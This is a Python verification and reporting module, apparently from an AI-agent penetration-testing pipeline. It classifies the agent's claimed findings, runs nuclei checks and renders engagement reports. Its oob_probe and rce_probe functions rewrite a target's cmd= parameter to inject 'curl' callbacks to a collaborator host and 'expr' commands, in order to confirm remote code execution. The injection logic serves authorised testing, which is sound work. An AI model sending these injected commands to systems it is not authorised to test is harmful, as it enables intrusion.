#!/usr/bin/env python3
"""Phase 6/7 — finding verification + structured report.

The agent's write_report records what it *claims* it found. This module decides
whether each finding is actually supported by its evidence, and renders a
structured engagement report. That cuts false positives and produces the signal
Phase 8 (self-improving loop) trains on.

classify_finding(finding) -> (verdict, reason)
  confirmed      : evidence shows concrete compromise (command output, file
                   contents, a reflected proof) — exploitation really happened.
  false_positive : the tool failed or there is no evidence at all.
  needs_review   : a plausible but unproven claim (a detector matched, an HTTP
                   200, "may be vulnerable") — a human or a code-gen verifier
                   should confirm.

generate_report(findings, target, mode) -> dict
  summary counts (by verdict + severity) plus the classified findings; write it
  to feedback/reports/ and route each finding to feedback/{confirmed,
  false_positives,needs_review}/ for Phase 8.
"""
import json
import os
import re
import secrets
import time
import urllib.parse

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
FEEDBACK = os.path.join(REPO, "feedback")

# Outcome-based 5-verdict vocabulary for the Verified Pentest Pipeline.
# Existing classify_finding/generate_report remain intact for loop.py back-compat.
CONFIRMED_HARD = "confirmed_hard"
CONFIRMED_OBSERVED = "confirmed_observed"
REFUTED = "refuted"
INCONCLUSIVE = "inconclusive"
SKIPPED = "skipped"

PIPELINE_VERDICTS = frozenset({
    CONFIRMED_HARD,
    CONFIRMED_OBSERVED,
    REFUTED,
    INCONCLUSIVE,
    SKIPPED,
})

_TEMPLATE_ID_RE = re.compile(r"^[A-Za-z0-9._-]+$")


def classify_from_proof(kind: str, proof: dict | None) -> tuple[str, str]:
    """Map a captured proof dict ({signal, artifact, reason}) to one of the five
    pipeline verdicts. Never reads model-authored text."""
    if not isinstance(proof, dict):
        return INCONCLUSIVE, "no proof attempt returned"
    sig = proof.get("signal")
    reason = _clean(proof.get("reason") or "", 160)
    if sig == "hard":
        return CONFIRMED_HARD, reason or "execution-only out-of-band proof confirmed"
    if sig == "observed":
        return CONFIRMED_OBSERVED, reason or "observation-only proof confirmed"
    if sig == "absent":
        return REFUTED, reason or "tested cleanly; vulnerability signal absent"
    return INCONCLUSIVE, reason or "verification could not complete"


def curated_detector(cand, ctx, dispatch_fn=None) -> dict | None:
    """Tier-1 curated detector (nuclei template check), now trying EVERY
    applicable template id so one clean template can't mask a hit on another.

    Returns None when no curated template applies or all of them error (so the
    caller falls through to Tier-2 proof-shapes instead of falsely refuting),
    otherwise the strongest per-template result (first `observed`, else `absent`
    if at least one template ran clean)."""
    enr = getattr(cand, "enrichment", None) or {}
    tids = []
    if enr.get("template_id"):
        tids.append(str(enr["template_id"]))
    for t in enr.get("nuclei_templates") or []:
        if str(t) not in tids:
            tids.append(str(t))
    if not tids and enr.get("has_detection") and getattr(cand, "cve", ""):
        tids.append(str(cand.cve))
    # Filter to safe allowlisted template IDs
    tids = [t for t in tids if _TEMPLATE_ID_RE.match(t)]
    if not tids:
        return None

    raw_url = enr.get("url") or (
        f"https://{cand.target}:{cand.port}" if getattr(cand, "port", None) in (443, 8443)
        else f"http://{cand.target}" + (f":{cand.port}" if getattr(cand, "port", None) else "")
    )
    match_extra = [getattr(cand, "cve", "").lower()] if getattr(cand, "cve", "") else []

    saw_absent = False
    for template_id in tids:
        scoped = ctx.scope_url(raw_url)
        if scoped is None:
            return None
        if dispatch_fn is not None:
            res = dispatch_fn("run_tool", {"tool": "nuclei", "target": scoped, "template_id": template_id}, ctx)
        else:
            import dispatch as _disp
            res = _disp.run_nuclei_template(scoped, template_id, ctx)

        txt = (res or "").strip()
        if not txt:
            saw_absent = True
            continue
        low = txt.lower()
        # Tool failure / missing template -> try the next template (never falsely refute!)
        if any(low.startswith(p) for p in ("[refused", "[timeout", "[tool not", "[docker not", "[no templates", "[unknown")):
            continue
        if low.startswith("[exit 0, no output]"):
            saw_absent = True
            continue
        if low.startswith("[exit "):
            continue

        # Confirm the hit line actually matches this template_id or CVE (no misattribution!)
        match_tokens = [template_id.lower()] + match_extra
        for line in txt.splitlines():
            ll = line.lower()
            if any(f"[{tok}]" in ll or tok in ll for tok in match_tokens):
                return {
                    "signal": "observed",
                    "artifact": _clean(line, 300),
                    "reason": f"curated detector hit ({template_id})",
                }
        # ran clean against this candidate -> remember, keep trying the rest
        saw_absent = True

    if saw_absent:
        return {"signal": "absent", "artifact": "", "reason": f"curated templates {', '.join(tids)} did not match"}
    return None


def _stronger_proof(a, b):
    """Pick the stronger of two proof dicts: hard > observed > absent > None
    (inconclusive). Used so a refuted Tier-1 detector can never bury a Tier-2
    proof-shape that confirms the same candidate through a different angle."""
    def rank(p):
        if not isinstance(p, dict):
            return -1
        return {"hard": 3, "observed": 2, "absent": 1}.get(p.get("signal"), -1)
    return a if rank(a) >= rank(b) else b


def verify_candidate(cand, ctx, params=None, dispatch_fn=None, fetch=None, oob=None, handshake_fn=None):
    """Per-candidate verification: Tier-1 curated detector -> Tier-2 proof-shape.

    When Tier-1 confirms (hard/observed) it wins and Tier-2 is skipped (least
    intrusive). When Tier-1 is absent/refuted OR has no applicable template, the
    Tier-2 proof-shape still runs and the two results are combined by strongest
    signal — a clean nuclei template no longer short-circuits the second angle.
    Mutates and returns `cand` with verdict, proof_artifact, and verdict_reason."""
    import proof_shapes as PS

    tier1 = curated_detector(cand, ctx, dispatch_fn=dispatch_fn)
    if tier1 is not None and tier1.get("signal") in ("hard", "observed"):
        proof = tier1
    else:
        tier2 = PS.run_proof_shape(
            cand, ctx, params=params, fetch=fetch, oob=oob, handshake_fn=handshake_fn
        )
        proof = _stronger_proof(tier1, tier2)
    verdict, reason = classify_from_proof(cand.kind, proof)
    cand.verdict = verdict
    cand.proof_artifact = _clean((proof or {}).get("artifact", ""), 500)
    cand.verdict_reason = reason
    return cand

def _clean(s, cap=400):
    """Collapse to a single safe line: drop control chars + newlines and the
    markdown-structural characters an attacker-influenced string could use to
    forge report headings/verdict markers. For display and for the stored copy."""
    s = "".join(ch for ch in str(s or "") if ch == " " or (ch >= " " and ch != "\x7f"))
    s = re.sub(r"\s+", " ", s).strip()
    s = s.lstrip("#>*`-| ").replace("```", "")
    return s[:cap]


def classify_finding(finding, attested=False):
    """Verdict from a finding. No verdict is ever derived from the free-text
    `evidence` (it is model-authored from target-controlled output, so it can
    forge proof OR forge a failure marker to suppress a real finding):
      - confirmed      : ONLY when `attested` is True — set by the trusted
                         out-of-band verifier (nonce re-test), never from finding data.
      - false_positive : ONLY when there is literally no evidence.
      - needs_review   : everything else (default), until a verifier attests it.
    `attested` MUST be passed by the caller from the verifier channel, not read
    from the finding dict (which the model controls)."""
    ev = (finding.get("evidence", "") or "").strip()
    # Trusted channel first: a verifier attestation can never be overridden by
    # the absence of model-controlled evidence.
    if attested:
        return "confirmed", "verified out-of-band (callback + execution signal)"
    if not ev:
        return "false_positive", "no evidence recorded"
    return "needs_review", "claimed by the agent — requires out-of-band verification"


_CMD_PARAM = re.compile(r"(cmd=)([^&\s'\"]*)", re.IGNORECASE)

# Out-of-band collaborator (e.g. interactsh / Burp Collaborator / a self-hosted
# DNS+HTTP sink). Set AGENT_OOB_HOST to its domain and AGENT_OOB_LOG to a file it
# appends each received interaction to. This is the ONLY sound RCE confirmation:
# the target must initiate an outbound connection carrying a unique token, which
# a non-executing target cannot fabricate and cannot derive from the request.
OOB_HOST = os.environ.get("AGENT_OOB_HOST", "")
OOB_LOG = os.environ.get("AGENT_OOB_LOG", "")


def _oob_host():
    return os.environ.get("AGENT_OOB_HOST", OOB_HOST)


def _oob_log():
    return os.environ.get("AGENT_OOB_LOG", OOB_LOG)


def oob_probe(finding):
    """cmd= probe that makes the target call out to our collaborator with a
    unique token. Returns (probe_url, token), or None if OOB isn't configured or
    the finding has no cmd= RCE URL. Only an executing host initiates the
    callback — reflection/derivation cannot."""
    host = _oob_host()
    if not host:
        return None
    url = _rce_url(finding)
    if not url:
        return None
    token = "t" + secrets.token_hex(12)
    # Local/Docker OOB listeners (e.g. host.docker.internal:18999 or 127.0.0.1:PORT)
    # cannot resolve arbitrary subdomains; use path-based token URL there while
    # keeping subdomain+path for real wildcard collaborator domains.
    if ":" in host or host.startswith(("127.", "localhost", "host.docker.internal")):
        cb_url = f"http://{host}/{token}"
    else:
        cb_url = f"http://{token}.{host}/{token}"
    cmd = urllib.parse.quote(f"curl {cb_url}")
    return _CMD_PARAM.sub(lambda mm: mm.group(1) + cmd, url, count=1), token


def oob_confirmed(token):
    """True iff the collaborator logged an interaction carrying token. NOTE: the
    token travels inside the request, so a non-executing intermediary that
    fetches URLs (an SSRF scanner, a link-preview bot, a WAF) could also trigger
    the callback. On its own this is therefore NOT proof of execution — the
    caller must also require an execution-only signal (see the loop: OOB callback
    AND the in-band computed result). Read from the collaborator's log, a channel
    the target cannot write to."""
    log_path = _oob_log()
    if not log_path or not token or not os.path.exists(log_path):
        return False
    try:
        with open(log_path, encoding="utf-8", errors="ignore") as fh:
            return token in fh.read()
    except Exception:
        return False


def _rce_url(finding):
    text = f"{finding.get('title','')} {finding.get('evidence','')}"
    m = re.search(r"https?://\S*cmd=\S+", text)
    if not m:
        return None
    url = m.group(0).rstrip(".,);'\"")
    return url if _CMD_PARAM.search(url) else None


# --- in-band ADVISORY signal (NOT confirmation) ---------------------------
# The operands are sent to the target, so the result is derivable from the
# request — an adversarial target can fake it. This therefore NEVER yields
# 'confirmed'; it only tells the operator "the RCE reproduced in-band, go
# OOB-confirm". Kept because it's useful signal on a non-deceptive target.
def rce_probe(finding):
    """(probe_url, expected) running `expr <a> + <b>` (addition — no '*' glob
    ambiguity between shell and exec execution). Advisory only."""
    url = _rce_url(finding)
    if not url:
        return None
    a = secrets.randbelow(900000) + 100000
    b = secrets.randbelow(900000) + 100000
    expected = str(a + b)
    cmd = urllib.parse.quote(f"expr {a} + {b}")
    return _CMD_PARAM.sub(lambda mm: mm.group(1) + cmd, url, count=1), expected


def inband_rce_signal(probe_url, expected, result):
    """Advisory: True if the computed result appears in command-output position
    (reflected request stripped across encodings first). Not proof of execution
    against an adversarial target — never promote to 'confirmed' on this alone."""
    clean = result or ""
    for form in (probe_url, urllib.parse.unquote(probe_url), urllib.parse.quote(probe_url)):
        clean = clean.replace(form, "")
    # require it on a line boundary (expr's output line), not just anywhere
    return re.search(rf"(?m)^\s*{re.escape(expected)}\s*$", clean) is not None


def generate_report(findings, target, mode, persist=True, attested_idx=frozenset()):
    """attested_idx: indices of findings the TRUSTED verifier attested (nonce
    re-test). Attestation is taken only from here — never from f['attested'],
    which the model could inject via write_report args."""
    classified = []
    counts = {"confirmed": 0, "false_positive": 0, "needs_review": 0}
    sev_counts = {}
    for i, f in enumerate(findings):
        verdict, reason = classify_finding(f, attested=(i in attested_idx))
        counts[verdict] += 1
        sev = _clean(f.get("severity") or "unknown", 24).lower()
        sev_counts[sev] = sev_counts.get(sev, 0) + 1
        # store sanitized, strongly-shaped fields so target-controlled free text
        # can't forge verdict markers or structure downstream (report / Phase 8)
        classified.append({
            "title": _clean(f.get("title"), 160),
            "severity": sev,
            "evidence": _clean(f.get("evidence"), 500),
            "remediation": _clean(f.get("remediation"), 300),
            "target": _clean(f.get("target"), 80),
            "verdict": verdict,
            "verdict_reason": reason,
            "_obs": _clean(f.get("_obs"), 2000),
        })

    report = {
        "target": target,
        "mode": mode,
        "generated": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "totals": {"findings": len(findings), **counts, "by_severity": sev_counts},
        "findings": classified,
    }
    if persist:
        _persist(report, classified)
    return report


def _persist(report, classified):
    ts = time.strftime("%Y%m%d-%H%M%S")
    safe = re.sub(r"[^A-Za-z0-9_.-]", "_", report["target"])[:40]
    rdir = os.path.join(FEEDBACK, "reports")
    os.makedirs(rdir, exist_ok=True)
    base = os.path.join(rdir, f"{safe}_{ts}")
    # `_obs` is scorer-internal provenance (raw target-controlled tool output); never
    # persist it to the report artifacts or the Phase 8 training bucket.
    report_public = dict(report)
    report_public["findings"] = [
        {k: v for k, v in f.items() if k != "_obs"} for f in report["findings"]
    ]
    classified_public = [{k: v for k, v in c.items() if k != "_obs"} for c in classified]
    with open(base + ".json", "w", encoding="utf-8") as f:
        json.dump(report_public, f, indent=2, ensure_ascii=False)
    with open(base + ".md", "w", encoding="utf-8") as f:
        f.write(render_markdown(report_public))
    # route each finding to its verdict bucket for Phase 8
    for c in classified_public:
        bucket = {"confirmed": "confirmed", "false_positive": "false_positives",
                  "needs_review": "needs_review"}[c["verdict"]]
        bdir = os.path.join(FEEDBACK, bucket)
        os.makedirs(bdir, exist_ok=True)
        with open(os.path.join(bdir, "findings.jsonl"), "a", encoding="utf-8") as f:
            f.write(json.dumps(c, ensure_ascii=False) + "\n")
    report["_report_path"] = base + ".md"


def render_markdown(report):
    t = report["totals"]
    lines = [f"# Penetration test report — {report['target']}",
             f"*Generated {report['generated']} · mode: {report['mode']}*", "",
             "## Summary",
             f"- Findings: **{t['findings']}** "
             f"(confirmed **{t['confirmed']}**, needs-review {t['needs_review']}, "
             f"false-positive {t['false_positive']})",
             f"- By severity: " + ", ".join(f"{k}: {v}" for k, v in sorted(t["by_severity"].items())),
             "", "## Findings"]
    order = {"confirmed": 0, "needs_review": 1, "false_positive": 2}
    for c in sorted(report["findings"], key=lambda x: order[x["verdict"]]):
        mark = {"confirmed": "✅ CONFIRMED", "needs_review": "⚠️ NEEDS REVIEW",
                "false_positive": "❌ FALSE POSITIVE"}[c["verdict"]]
        lines += [f"### {mark} — {c.get('title','(untitled)')[:120]}",
                  f"- Severity: {c.get('severity','?')}",
                  f"- Verdict: {c['verdict']} ({c['verdict_reason']})",
                  f"- Evidence: {(c.get('evidence','') or '')[:300]}",
                  f"- Remediation: {(c.get('remediation','') or '')[:200]}", ""]
    return "\n".join(lines)


def _main():
    # Verify a findings jsonl: python -I agent/verify.py <findings.jsonl> <target>
    import sys
    path = sys.argv[1]
    target = sys.argv[2] if len(sys.argv) > 2 else "unknown"
    with open(path, encoding="utf-8") as fh:
        findings = [json.loads(l) for l in fh if l.strip()]
    rep = generate_report(findings, target, "offline")
    print(render_markdown(rep))
    print(f"\n[report -> {rep.get('_report_path')}]")


if __name__ == "__main__":
    _main()
